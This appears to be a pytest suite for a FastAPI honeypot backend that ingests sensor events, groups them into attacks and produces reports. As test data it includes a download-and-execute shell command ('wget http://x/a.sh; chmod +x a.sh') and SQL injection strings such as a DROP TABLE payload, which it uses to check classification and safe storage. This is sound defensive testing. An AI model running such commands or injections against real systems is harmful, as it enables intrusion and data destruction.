from fastapi.testclient import TestClient

from app.main import create_app
from app.shared.config import Settings
from tests.helpers import FakeNotifier

SENSOR = {"X-API-Key": "clave-1"}
ADMIN = {"X-Admin-Key": "admin-secreta"}


def make_client():
    settings = Settings(
        database_path=":memory:",
        sensor_keys={"nivel1-abierto": "clave-1", "nivel2-medio": "clave-2"},
        admin_key="admin-secreta",
    )
    return TestClient(create_app(settings, FakeNotifier()))


def post(client, **event):
    return client.post("/api/v1/events", headers=SENSOR, json=event)


def force_close(client):
    """Cierra los ataques como si hubieran pasado 30 min de inactividad."""
    import time

    return client.app.state.repo.close_idle(cutoff=time.time() + 10, now=time.time())


def test_ingest_requires_valid_sensor_key():
    with make_client() as c:
        body = {"type": "connection", "src_ip": "203.0.113.5"}
        assert c.post("/api/v1/events", json=body).status_code == 401
        assert c.post("/api/v1/events", headers={"X-API-Key": "mala"}, json=body).status_code == 401
        assert c.post("/api/v1/events", headers=SENSOR, json=body).status_code == 202


def test_events_group_by_type_and_ack_says_which():
    with make_client() as c:
        a = post(c, type="connection", src_ip="203.0.113.5", dst_port=22).json()
        b = post(c, type="connection", src_ip="203.0.113.5", dst_port=23).json()
        d = post(c, type="login_failed", src_ip="203.0.113.5", username="root").json()
        assert a["attack_id"] == b["attack_id"] != d["attack_id"]
        assert a["new_attack"] and not b["new_attack"] and d["new_attack"]
        assert (a["attack_type"], d["attack_type"]) == ("recon", "brute_force")


def test_input_validation():
    with make_client() as c:
        assert post(c, type="connection", src_ip="no-es-ip").status_code == 422
        assert post(c, type="file_download", src_ip="203.0.113.5", sha256="abc").status_code == 422
        assert post(c, type="nmap", src_ip="203.0.113.5").status_code == 422
        # el sensor sale de la API key; mandarlo en el body esta prohibido
        assert post(c, type="connection", src_ip="203.0.113.5",
                    sensor="nivel2-medio").status_code == 422


def test_front_only_sees_closed_attacks_by_default():
    with make_client() as c:
        post(c, type="command", src_ip="203.0.113.5", command="id")
        assert c.get("/api/v1/attacks").status_code == 401
        assert c.get("/api/v1/attacks", headers=ADMIN).json() == []          # aun activo
        assert len(c.get("/api/v1/attacks?status=open", headers=ADMIN).json()) == 1
        force_close(c)
        closed = c.get("/api/v1/attacks", headers=ADMIN).json()
        assert len(closed) == 1 and closed[0]["status"] == "closed"
        assert closed[0]["type_label"] == "Intrusión"


def test_filters_and_validation_of_list():
    with make_client() as c:
        post(c, type="connection", src_ip="203.0.113.5", dst_port=22)
        post(c, type="login_failed", src_ip="198.51.100.9", username="a")
        force_close(c)
        url = "/api/v1/attacks"
        assert len(c.get(f"{url}?type=recon", headers=ADMIN).json()) == 1
        assert len(c.get(f"{url}?ip=198.51.100.9", headers=ADMIN).json()) == 1
        assert len(c.get(f"{url}?min_severity=2", headers=ADMIN).json()) == 1
        assert len(c.get(f"{url}?period=7d", headers=ADMIN).json()) == 2
        assert c.get(f"{url}?type=otro", headers=ADMIN).status_code == 422
        assert c.get(f"{url}?period=xx", headers=ADMIN).status_code == 422


def test_attack_detail_and_report_only_when_closed():
    with make_client() as c:
        res = post(c, type="command", src_ip="203.0.113.5",
                   command="wget http://x/a.sh; chmod +x a.sh").json()
        aid = res["attack_id"]
        assert c.get(f"/api/v1/attacks/{aid}", headers=ADMIN).json()["events"][0]["data"]["command"]
        assert c.get(f"/api/v1/attacks/{aid}/report", headers=ADMIN).status_code == 409
        force_close(c)
        report = c.get(f"/api/v1/attacks/{aid}/report", headers=ADMIN)
        assert report.status_code == 200
        body = report.json()
        assert any(t.startswith("T1105") for t in body["techniques"])
        assert body["attack"]["severity"] == 5 and len(body["timeline"]) == 1
        assert c.get("/api/v1/attacks/999", headers=ADMIN).status_code == 404
        assert c.get("/api/v1/attacks/999/report", headers=ADMIN).status_code == 404


def test_general_report_stats_and_compare():
    with make_client() as c:
        post(c, type="connection", src_ip="203.0.113.5", dst_port=22)
        post(c, type="login_failed", src_ip="203.0.113.5", username="root", password="123")
        post(c, type="command", src_ip="203.0.113.5", command="ls")
        c.post("/api/v1/events", headers={"X-API-Key": "clave-2"},
               json={"type": "connection", "src_ip": "198.51.100.9", "dst_port": 80})
        force_close(c)
        report = c.get("/api/v1/reports?period=24h", headers=ADMIN).json()
        assert report["totals"] == {"attacks": 4, "unique_ips": 2}
        top = next(r for r in report["ips"] if r["ip"] == "203.0.113.5")
        assert top["attacks"] == 3 and top["furthest_reached"] == "Intrusión"
        assert report["top_usernames"][0] == {"value": "root", "count": 1}
        overview = c.get("/api/v1/stats/overview", headers=ADMIN).json()
        assert "ips" not in overview and overview["totals"]["attacks"] == 4
        rows = {r["sensor"]: r for r in c.get("/api/v1/stats/compare", headers=ADMIN).json()}
        assert rows["nivel1-abierto"]["closed_attacks"] == 3
        assert rows["nivel2-medio"]["closed_attacks"] == 1
        assert rows["nivel1-abierto"]["seconds_to_first_attack"] is not None
        assert c.get("/api/v1/reports?period=zz", headers=ADMIN).status_code == 422


def test_heartbeat_and_sensor_list():
    with make_client() as c:
        assert c.post("/api/v1/heartbeat").status_code == 401
        ok = c.post("/api/v1/heartbeat", headers=SENSOR, json={"honeypot": "cowrie", "version": "2.5"})
        assert ok.status_code == 200 and ok.json()["status"] == "ok"
        assert c.post("/api/v1/heartbeat", headers=SENSOR).status_code == 200   # cuerpo opcional
        assert c.get("/api/v1/sensors").status_code == 401
        sensors = c.get("/api/v1/sensors", headers=ADMIN).json()
        assert sensors[0]["name"] == "nivel1-abierto" and sensors[0]["online"] is True
        assert sensors[0]["info"] == {"honeypot": "cowrie", "version": "2.5"}


def test_admin_key_missing_fails_closed():
    settings = Settings(database_path=":memory:", sensor_keys={"s": "k"}, admin_key="")
    with TestClient(create_app(settings, FakeNotifier())) as c:
        assert c.get("/api/v1/attacks", headers={"X-Admin-Key": ""}).status_code == 503


def test_sql_injection_stays_as_data():
    with make_client() as c:
        post(c, type="login_failed", src_ip="203.0.113.5", username="'; DROP TABLE attacks; --")
        force_close(c)
        rows = c.get("/api/v1/attacks", headers=ADMIN).json()
        assert len(rows) == 1
        assert "'; DROP TABLE attacks; --" in rows[0]["summary"]["usernames"]
        assert c.get("/api/v1/attacks?ip=' OR 1=1 --", headers=ADMIN).status_code == 422
